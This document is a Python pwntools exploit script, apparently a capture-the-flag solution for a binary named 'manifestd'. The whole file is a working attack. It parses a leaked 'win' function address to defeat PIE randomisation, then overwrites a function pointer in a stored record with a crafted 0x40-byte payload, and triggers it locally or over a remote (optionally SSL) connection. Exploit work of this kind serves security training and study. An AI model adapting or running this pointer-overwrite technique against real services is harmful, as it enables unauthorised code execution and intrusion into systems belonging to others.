#!/usr/bin/env python3
import re
from pwn import *
context.update(arch='amd64', os='linux', log_level='info')
BIN = "files/manifestd"
WIN_OFF = 0x11e9
def start():
    if args.REMOTE:
        if args.SSL: return remote(args.HOST, int(args.PORT), ssl=True)
        return remote(args.HOST, int(args.PORT))
    return process(BIN)
def menu(io, c): io.recvuntil(b"> "); io.sendline(str(c).encode())
def add(io): menu(io,1); io.recvuntil(b"code: "); io.sendline(b"AAAA")
def show(io,i): menu(io,3); io.recvuntil(b"idx: "); io.sendline(str(i).encode()); return io.recvline()
def edit(io,i,p):
    assert len(p)==0x40; menu(io,2); io.recvuntil(b"idx: "); io.sendline(str(i).encode()); io.send(p)
def run(io,i): menu(io,4); io.recvuntil(b"idx: "); io.sendline(str(i).encode())
io=start(); io.recvuntil(b"manifestd ready")
add(io)
line=show(io,0)
win_leak=int(re.search(rb"win=(0x[0-9a-fA-F]+)",line).group(1),16)
pie_base=win_leak-WIN_OFF
edit(io,0,b"A"*0x20+p64(pie_base+WIN_OFF)+b"B"*0x18)
run(io,0)
data=io.recvall(timeout=5)
print(data.decode(errors="replace"))